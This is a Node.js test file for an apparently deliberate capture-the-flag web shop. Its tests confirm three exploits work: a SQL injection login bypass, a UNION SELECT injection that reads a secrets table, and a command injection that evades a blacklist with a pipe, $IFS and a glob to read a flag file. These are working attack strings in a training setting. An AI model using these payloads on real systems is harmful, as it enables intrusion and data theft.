// Challenges 1-3 (owner A). Each test shows the attack works and that normal use still works.
const { test, before, after } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('fs');
const { startShop } = require('../helpers/server');
const { Client, flagIn } = require('../helpers/client');
const flag = require('../../config/flags');

let shop;
before(async () => { shop = await startShop(); });
after(() => shop.close());

const adminByInjection = async () => {
  const c = new Client(shop.url);
  await c.login("admin' --", 'anything');
  return c;
};

// Challenge 1 - Admin Login
test('1: "admin\' --" logs in as admin and reveals flag 1', async () => {
  const c = new Client(shop.url);
  const res = await c.login("admin' --", 'anything');
  assert.equal(res.status, 302);
  const profile = (await c.get('/profile')).text;
  assert.match(profile, /<td>admin<\/td>/);
  assert.equal(flagIn(profile), flag(1));
});

test('1: a quote in the username is a failed login, not a server error', async () => {
  assert.equal((await new Client(shop.url).login("'", 'x')).status, 401);
});

test('1: a normal login does not reveal flag 1', async () => {
  const c = new Client(shop.url);
  await c.login('bob', 'B0b-the-builder');
  assert.equal(flagIn((await c.get('/profile')).text), null);
});

// Challenge 2 - Leaky Search
const search = async (q) => (await new Client(shop.url).get(`/products?q=${encodeURIComponent(q)}`)).text;

test('2: UNION SELECT on the search reads flag 2 from the secrets table', async () => {
  const html = await search("zzz%') UNION SELECT id,value,name,0,'s','/images/products/notes.svg',0,0 FROM secrets--");
  assert.equal(flagIn(html), flag(2));
});

test('2: a wrong column count shows the database error', async () => {
  assert.match(await search("zzz%') UNION SELECT 1,2,3 --"), /Search failed: .*same number of result columns/);
});

test('2: a normal search still finds products and leaks nothing', async () => {
  const html = await search('mug');
  assert.match(html, /Coffee Mug/);
  assert.equal(flagIn(html), null);
});

// Challenge 3 - Server Check (needs a POSIX shell: runs on Linux/macOS and in CI)
const posix = process.platform !== 'win32';
const ping = async (c, host) => (await c.post('/admin/tools/ping', { host })).text;

test('3: the flag file is written at startup', () => {
  assert.equal(fs.readFileSync(process.env.SERVER_FLAG_FILE, 'utf8').trim(), flag(3));
});

test('3: the blacklist refuses ; & space cat and flag', async () => {
  const c = await adminByInjection();
  for (const [host, bad] of [['1;id', ';'], ['1&id', '&amp;'], ['1 id', ' '], ['cat', 'cat'], ['FLAG', 'flag']]) {
    assert.ok((await ping(c, host)).includes(`Forbidden input detected: &#34;${bad}&#34;`), host);
  }
});

test('3: a pipe, $IFS and a glob read flag 3', { skip: !posix && 'needs a POSIX shell' }, async () => {
  const c = await adminByInjection();
  const dir = require('path').dirname(process.env.SERVER_FLAG_FILE);
  // The page may also show the flash message of the admin login (flag 1): look for flag 3 itself.
  assert.ok((await ping(c, `127.0.0.1|head$IFS${dir}/fl*`)).includes(flag(3)));
});
